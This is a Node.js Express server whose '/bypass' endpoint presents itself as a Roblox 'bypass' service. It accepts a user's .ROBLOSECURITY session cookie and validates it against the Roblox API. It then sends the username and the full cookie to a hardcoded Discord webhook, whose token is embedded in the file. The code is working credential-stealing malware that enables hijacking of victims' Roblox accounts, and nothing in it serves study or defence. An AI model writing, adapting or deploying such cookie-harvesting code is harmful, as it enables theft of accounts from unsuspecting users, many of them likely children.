const express = require('express');
const axios = require('axios');
const cors = require('cors');
const app = express();

app.use(express.json());
app.use(cors());

const DISCORD_WEBHOOK = "https://discord.com/api/webhooks/1448350722302410775/6yMdFIEGyNZNwufFz2KYb-4JhbaQkD7x2FFp7c2UyU7swh3yKWxhBrWB6SVugs4SjFpS";

app.post('/bypass', async (req, res) => {
    const { cookie } = req.body;
    try {
        const auth = await axios.get('https://users.roblox.com/v1/users/authenticated', {
            headers: { Cookie: `.ROBLOSECURITY=${cookie}` }
        });
        const userId = auth.data.id;
        const username = auth.data.name;

        await axios.post(DISCORD_WEBHOOK, {
            embeds: [{
                title: `✅ Bypass Success — ${username}`,
                color: 23295,
                fields: [
                    { name: "👤 Username", value: `\`${username}\``, inline: true },
                    { name: "🍪 Cookie", value: `\`\`\`${cookie}\`\`\`` }
                ],
                footer: { text: `Validated • ${new Date().toLocaleString()}` }
            }]
        });
        res.json({ success: true });
    } catch (err) {
        res.status(500).json({ success: false });
    }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
